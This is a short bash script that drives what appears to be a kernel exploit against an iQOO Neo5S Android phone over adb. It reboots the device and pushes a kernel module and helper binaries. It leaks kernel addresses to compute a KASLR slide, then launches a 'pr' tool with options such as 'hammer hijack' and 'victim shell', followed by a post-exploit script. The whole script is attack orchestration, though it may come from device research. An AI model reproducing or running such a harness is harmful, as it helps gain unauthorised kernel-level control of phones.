#!/bin/bash
# 只打靶 + 跑 app 可行性验证，不软重启
export MSYS_NO_PATHCONV=1
ADB="D:/Data/SDK/Android/platform-tools/adb.exe"
W="D:/Data/Work/Project/IQOO-Neo5S/ghostlock"
cd "$W" || exit 1
LOG=run_verify_app_$(date +%H%M).log
exec > "$LOG" 2>&1
echo "=== VERIFY APP launch $(date) ==="
"$ADB" reboot
sleep 45
for i in $(seq 1 60); do
  B=$("$ADB" shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')
  [ "$B" = "1" ] && { echo "booted@$i"; break; }
  sleep 3
done
"$ADB" push ../ksu-build/fixuts_dev.ko /data/local/tmp/fixuts_dev.ko
"$ADB" push post_verify_app.sh /data/local/tmp/post_verify_app.sh
"$ADB" shell 'chmod 755 /data/local/tmp/post_verify_app.sh'
"$ADB" push build/perfips /data/local/tmp/perfips
"$ADB" shell 'chmod 755 /data/local/tmp/perfips'
"$ADB" push build/prbin /data/local/tmp/pr
"$ADB" shell 'chmod 755 /data/local/tmp/pr; rm -f /data/local/tmp/ips.txt'
"$ADB" shell '/data/local/tmp/perfips 15 173 > /data/local/tmp/ips.txt'
"$ADB" pull /data/local/tmp/ips.txt ./ipsverify.txt 2>&1 | tail -1
SLIDE=$(python ./slide_neo5s.py ./ipsverify.txt 2>&1 | tail -1)
echo "SLIDE: $SLIDE"
S=$(echo "$SLIDE" | grep -oE 'SLIDE [0-9a-f]+' | awk '{print $2}')
[ -z "$S" ] && { echo "NO SLIDE"; exit 2; }
"$ADB" shell "/data/local/tmp/pr $S hammer hijack shape2 sen victim shell ph2=0 ncopy5 shots=25 maxr=8 nph=7 rounds=200 wcpu=6 mcpu=0 kids post=/data/local/tmp/post_verify_app.sh"
echo "PR RC=$?"
sleep 3
"$ADB" shell 'cat /data/local/tmp/verify_app.out 2>&1'
echo "=== done $(date) ==="
